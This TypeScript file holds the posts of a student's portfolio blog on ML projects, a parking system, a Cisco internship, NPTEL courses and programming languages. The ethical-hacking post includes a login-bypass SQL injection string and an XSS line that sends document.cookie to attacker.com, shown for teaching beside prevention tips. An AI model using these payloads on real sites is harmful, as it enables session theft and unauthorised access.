export interface BlogPost {
  slug: string;
  title: string;
  excerpt: string;
  content: string;
  date: string;
  readTime: string;
  category: string;
  tags: string[];
}

export const blogPosts: BlogPost[] = [
  {
    slug: "explain-it-simply-ai-generative-ai-project",
    title: "Building Explain-It-Simply AI: A GenAI Tool for Age-Appropriate Explanations",
    excerpt:
      "How I built a Generative AI application that takes any complex topic and explains it in simple language tailored to the user's age or knowledge level — child, student, or expert.",
    content: `One of the most fascinating challenges in AI is not generating complex outputs, but making them understandable. Explain-It-Simply AI is my solution to this — a GenAI tool that simplifies any topic based on the user's preferred level.

## The Problem

We've all been there — reading a Wikipedia article about quantum physics or blockchain and getting more confused than when we started. The information is correct, but it isn't tailored to the reader.

**Explain-It-Simply AI** solves this by asking two things:
1. What topic do you want explained?
2. Who are you? (Child / Student / Expert)

## How It Works

The app uses a Large Language Model (LLM) with carefully engineered prompts to generate explanations at the right complexity level.

\`\`\`python
import google.generativeai as genai

genai.configure(api_key="YOUR_API_KEY")
model = genai.GenerativeModel("gemini-pro")

def explain_topic(topic: str, level: str) -> str:
    level_instructions = {
        "child":   "Explain like I'm 8 years old. Use simple words and fun analogies.",
        "student": "Explain like I'm a high school or college student. Use clear logic.",
        "expert":  "Explain with technical depth, assuming domain knowledge."
    }
    
    prompt = f"""
    Topic: {topic}
    Instruction: {level_instructions[level]}
    
    Provide a clear, well-structured explanation.
    """
    
    response = model.generate_content(prompt)
    return response.text

# Example
result = explain_topic("Machine Learning", "child")
print(result)
\`\`\`

## Sample Output

**Topic:** Neural Networks  
**Level:** Child

> "Imagine your brain has millions of tiny helpers called neurons. When you learn to ride a bike, these helpers talk to each other and get better at it every time you fall and try again. A neural network is like a computer's brain made of tiny digital helpers that learn the same way!"

**Level:** Expert

> "Neural networks are computational graphs composed of parameterized layers where each node applies an activation function to a weighted sum of inputs. During training, backpropagation computes gradients via the chain rule, and an optimizer (e.g., Adam) updates weights to minimize a loss function like cross-entropy."

## Key Features

- **Three levels:** Child, Student, Expert
- **Any topic:** Science, history, technology, medicine
- **Instant response** via Generative AI API
- **Clean web interface** for easy access

## What I Learned

- Prompt engineering is a skill — the quality of output depends heavily on how you frame the instruction
- LLMs are incredibly versatile when given the right context
- Building user-friendly GenAI apps requires thinking about the experience, not just the model

This project opened my eyes to how powerful generative AI can be when applied to real human problems like education and accessibility.`,
    date: "2026-04-25",
    readTime: "6 min read",
    category: "AI & ML",
    tags: ["Generative AI", "LLM", "Python", "NLP"],
  },
  {
    slug: "loan-approval-ml-model",
    title: "Building a Loan Approval Prediction Model with Machine Learning",
    excerpt:
      "How I built and trained a machine learning model to predict loan approval outcomes — from data preprocessing and feature engineering to model selection and evaluation.",
    content: `Loan approval is one of the classic machine learning problems — it has real-world impact, structured data, and clear evaluation metrics. Here's how I built my loan approval ML model from scratch.

## The Problem

Banks receive thousands of loan applications. Manually reviewing each one is slow and inconsistent. A machine learning model can analyze applicant data and predict approval with high accuracy.

## The Dataset

The dataset includes features like:
- Applicant income
- Co-applicant income
- Loan amount and term
- Credit history
- Property area
- Education and employment status

## Step 1: Data Preprocessing

\`\`\`python
import pandas as pd
import numpy as np
from sklearn.model_selection import train_test_split
from sklearn.preprocessing import LabelEncoder

df = pd.read_csv('loan_data.csv')

# Handle missing values
df['LoanAmount'].fillna(df['LoanAmount'].median(), inplace=True)
df['Credit_History'].fillna(df['Credit_History'].mode()[0], inplace=True)

# Encode categorical variables
le = LabelEncoder()
categorical_cols = ['Gender', 'Married', 'Education', 'Property_Area', 'Loan_Status']
for col in categorical_cols:
    df[col] = le.fit_transform(df[col])
\`\`\`

## Step 2: Feature Engineering

\`\`\`python
# Total income feature
df['TotalIncome'] = df['ApplicantIncome'] + df['CoapplicantIncome']
df['TotalIncome_log'] = np.log(df['TotalIncome'])

# Loan amount to income ratio
df['LoanAmountRatio'] = df['LoanAmount'] / df['TotalIncome']

X = df.drop('Loan_Status', axis=1)
y = df['Loan_Status']

X_train, X_test, y_train, y_test = train_test_split(X, y, test_size=0.2, random_state=42)
\`\`\`

## Step 3: Model Comparison

\`\`\`python
from sklearn.linear_model import LogisticRegression
from sklearn.ensemble import RandomForestClassifier, GradientBoostingClassifier
from sklearn.metrics import accuracy_score

models = {
    'Logistic Regression': LogisticRegression(),
    'Random Forest':       RandomForestClassifier(n_estimators=100),
    'Gradient Boosting':   GradientBoostingClassifier()
}

for name, model in models.items():
    model.fit(X_train, y_train)
    preds = model.predict(X_test)
    print(f"{name}: {accuracy_score(y_test, preds)*100:.2f}%")
\`\`\`

**Results:**
| Model | Accuracy |
|-------|----------|
| Logistic Regression | 80.5% |
| Random Forest | 82.1% |
| Gradient Boosting | 83.7% |

## Key Takeaways

- **Credit history** was the single most important feature
- Feature engineering (TotalIncome, LoanAmountRatio) improved accuracy significantly
- Gradient Boosting outperformed simpler models
- Always handle missing values before training — garbage in, garbage out

This project gave me a solid foundation in the end-to-end ML pipeline: data cleaning, feature engineering, model selection, and evaluation.`,
    date: "2026-04-20",
    readTime: "7 min read",
    category: "AI & ML",
    tags: ["Machine Learning", "Python", "scikit-learn", "Data Science"],
  },

  {
    slug: "building-parkvision-parking-system",
    title: "Building ParkVision: A Smart Parking System with YOLO and Twilio",
    excerpt:
      "How I built a real-time parking management system using YOLO-based object detection, web-based slot booking, and Twilio SMS notifications.",
    content: `ParkVision is one of my most exciting projects — a web-based parking system that combines computer vision, real-time slot management, and SMS automation.

## The Problem

Parking in urban areas is chaotic. Drivers waste time searching for spots, and parking lot owners have no real-time view of occupancy. I wanted to solve this with technology.

## The System Architecture

ParkVision has three core components:

1. **Web-based slot booking** — Users can book a parking slot in advance
2. **YOLO-based CCTV detection** — Cameras identify vehicles and detect unauthorized parking
3. **Twilio SMS integration** — Automated booking confirmations and parking updates

## YOLO Object Detection

YOLO (You Only Look Once) is a real-time object detection algorithm. We used it to process CCTV footage:

\`\`\`python
import cv2
from ultralytics import YOLO

model = YOLO('yolov8n.pt')

def detect_vehicles(frame):
    results = model(frame)
    vehicles = []
    for result in results:
        for box in result.boxes:
            if box.cls in [2, 3, 5, 7]:  # car, motorcycle, bus, truck
                vehicles.append(box.xyxy[0].tolist())
    return vehicles
\`\`\`

## Twilio SMS Notifications

Once a booking is confirmed, Twilio sends an instant SMS:

\`\`\`python
from twilio.rest import Client

def send_sms(to, message):
    client = Client(account_sid, auth_token)
    client.messages.create(
        body=message,
        from_=twilio_number,
        to=to
    )

send_sms("+91XXXXXXXXXX", "Your parking slot B3 is confirmed. Duration: 2 hours.")
\`\`\`

## Key Takeaways

- YOLO is incredibly powerful for real-time detection
- Twilio makes SMS automation dead simple
- Combining web, CV, and APIs creates truly impactful solutions

This project was presented at our college and received very positive feedback from faculty and peers.`,
    date: "2026-04-28",
    readTime: "6 min read",
    category: "Projects",
    tags: ["ParkVision", "YOLO", "Python", "Twilio"],
  },
  {
    slug: "cisco-networking-internship-experience",
    title: "My Cisco Networking Academy Internship: What I Learned",
    excerpt:
      "A deep dive into my internship at Cisco Networking Academy — designing network topologies, subnetting, and simulating real-world routing scenarios.",
    content: `Interning at Cisco Networking Academy was one of the most hands-on experiences of my engineering journey. Here's what I did and learned.

## What I Worked On

My internship ran from July to September 2025. My primary tasks were:

- Designing hierarchical network topologies using **Cisco Packet Tracer**
- Implementing proper **subnetting** and IP allocation
- Simulating real-world connectivity, routing, and traffic validation scenarios

## Hierarchical Network Design

A hierarchical network has three layers: Core, Distribution, and Access. I implemented this structure in Cisco Packet Tracer:

\`\`\`
[Internet]
    |
[Core Layer - Backbone Routers]
    |
[Distribution Layer - Layer 3 Switches]
    |
[Access Layer - Layer 2 Switches]
    |
[End Devices - PCs, Servers]
\`\`\`

## Subnetting in Practice

Given a network like 192.168.10.0/24, I divided it into subnets for different departments:

\`\`\`
192.168.10.0/26   → Admin    (62 hosts)
192.168.10.64/26  → Faculty  (62 hosts)
192.168.10.128/26 → Students (62 hosts)
192.168.10.192/26 → Servers  (62 hosts)
\`\`\`

## Routing Protocols

I configured both static and dynamic routing (OSPF) and validated traffic flow using ping and traceroute commands inside Packet Tracer.

## What I Gained

- A deep understanding of how enterprise networks are structured
- Practical experience with IP addressing and VLSM
- Confidence in diagnosing and resolving network issues
- A Cisco Networking Essentials certification

This internship reinforced that networking is the invisible backbone of everything we do digitally.`,
    date: "2026-04-18",
    readTime: "5 min read",
    category: "Networking",
    tags: ["Cisco", "Networking", "Internship", "Packet Tracer"],
  },
  {
    slug: "nptel-iot-topper-journey",
    title: "How I Scored Top 1% in NPTEL's IoT Course",
    excerpt:
      "My experience with the NPTEL Introduction to Internet of Things course — how I prepared, what I learned, and tips to score in the top percentile.",
    content: `Finishing in the Top 1% of NPTEL's Introduction to Internet of Things course was a proud moment. Here's how I approached it.

## Why I Chose This Course

IoT directly connects to my interest in building systems that bridge the physical and digital world — like ParkVision, where sensors and cameras interact with a web application.

## What the Course Covers

The NPTEL IoT course covers:
- IoT architecture and protocols (MQTT, CoAP, HTTP)
- Sensors, actuators, and edge devices
- Cloud platforms (AWS IoT, Google IoT)
- Security in IoT systems
- Real-world IoT applications

## My Study Strategy

\`\`\`
Week 1-2:   Watch all lecture videos at 1.25x speed
Week 3:     Review slides and note important concepts
Week 4:     Practice assignment questions from previous years
Week 5-6:   Mock tests and revisions
Week 7:     Final exam preparation and formula sheets
\`\`\`

## Key Concepts to Master

1. **MQTT Protocol** — Lightweight messaging for IoT devices
2. **REST vs MQTT** — When to use which protocol
3. **Edge vs Cloud** — Processing tradeoffs
4. **Security** — Authentication and encryption in constrained devices

## Tips to Score High

- Attend all live sessions — bonus marks are real
- Submit assignments on time — they contribute to the final grade
- Focus on the quiz patterns from Weeks 1-4
- Don't ignore application-based questions in the final exam

Scoring in the Top 1% showed me that consistent, structured learning beats last-minute cramming every time.`,
    date: "2026-04-10",
    readTime: "5 min read",
    category: "Certifications",
    tags: ["NPTEL", "IoT", "Certification", "Study Tips"],
  },
  {
    slug: "ethical-hacking-what-i-learned",
    title: "Ethical Hacking with NPTEL: A Top 2% Student's Perspective",
    excerpt:
      "What I learned from the NPTEL Ethical Hacking course, key topics covered, and why every CSE student should explore cybersecurity.",
    content: `Cybersecurity is more relevant than ever. After finishing in the Top 2% of NPTEL's Ethical Hacking course, here's what I want to share.

## Why Cyber Security Matters to Me

As someone building web applications and networking systems, understanding how they can be attacked is just as important as knowing how to build them. Ethical hacking gave me a defender's mindset.

## Course Highlights

The NPTEL Ethical Hacking course covers:

- Footprinting and reconnaissance
- Scanning networks and enumerating services
- System hacking and password cracking
- Web application attacks (SQL injection, XSS)
- Wireless network security
- Cryptography fundamentals

## Key Attack Types I Studied

### SQL Injection
\`\`\`sql
-- Malicious input that bypasses authentication
' OR '1'='1
-- Always returns true, bypasses login

-- Safe parameterized query (prevention)
SELECT * FROM users WHERE username = ? AND password = ?
\`\`\`

### Cross-Site Scripting (XSS)
\`\`\`javascript
// Malicious script injected into a webpage
<script>document.location='http://attacker.com?c='+document.cookie</script>

// Prevention: sanitize and encode all user inputs
\`\`\`

## What Changed in How I Code

- I now always validate and sanitize user inputs
- I use HTTPS and understand why it matters
- I think about attack surfaces when designing systems
- Password hashing is non-negotiable

## Why Every CSE Student Should Do This

Cybersecurity is no longer optional. Whether you build web apps, mobile apps, or networks — knowing how attackers think makes you a significantly better developer.`,
    date: "2026-04-02",
    readTime: "6 min read",
    category: "Cyber Security",
    tags: ["Ethical Hacking", "NPTEL", "Cyber Security", "SQL Injection"],
  },
  {
    slug: "python-java-c-which-to-learn-first",
    title: "Python vs Java vs C: Which Should a CSE Student Learn First?",
    excerpt:
      "Having worked with all three languages in my curriculum and personal projects, here's my honest take on which to learn first and why.",
    content: `As a CSE student who has used Python, Java, and C in both academics and personal projects, I'm often asked: which language should I learn first?

## My Experience With Each

### C — The Foundation
C was my first language in college. It's not the most exciting, but learning it builds the strongest foundation.

\`\`\`c
#include <stdio.h>

int main() {
    int arr[5] = {5, 2, 8, 1, 9};
    // Manual memory, pointers, and control
    for(int i = 0; i < 5; i++) {
        printf("%d ", arr[i]);
    }
    return 0;
}
\`\`\`

C teaches you: memory management, pointers, how computers actually work.

### Java — Object-Oriented Thinking
Java was next, and it introduced me to OOP properly. I also scored Top 5% in NPTEL's Java course.

\`\`\`java
public class ParkingSlot {
    private String slotId;
    private boolean isOccupied;

    public ParkingSlot(String slotId) {
        this.slotId = slotId;
        this.isOccupied = false;
    }

    public void book() {
        this.isOccupied = true;
    }
}
\`\`\`

Java teaches you: OOP, strong typing, design patterns.

### Python — Practical Power
Python is what I used for ParkVision's YOLO integration and data science experiments. It's the fastest language to go from idea to working code.

\`\`\`python
# 5 lines to detect and classify vehicles
from ultralytics import YOLO
model = YOLO('yolov8n.pt')
results = model('parking_lot.jpg')
results[0].show()
\`\`\`

Python teaches you: rapid prototyping, scripting, ML/AI, automation.

## My Recommendation

1. **Start with C** — Understand fundamentals and memory
2. **Move to Java** — Learn OOP and structured thinking
3. **Add Python** — Build real projects fast

All three are in our CSE curriculum for a reason. Master the concepts behind each, not just the syntax.`,
    date: "2026-03-25",
    readTime: "5 min read",
    category: "Programming",
    tags: ["Python", "Java", "C", "Learning"],
  },
];

export const categories = [
  "All",
  "AI & ML",
  "Projects",
  "Networking",
  "Certifications",
  "Cyber Security",
  "Programming",
];

export function getPostBySlug(slug: string): BlogPost | undefined {
  return blogPosts.find((post) => post.slug === slug);
}

export function getPostsByCategory(category: string): BlogPost[] {
  if (category === "All") return blogPosts;
  return blogPosts.filter((post) => post.category === category);
}
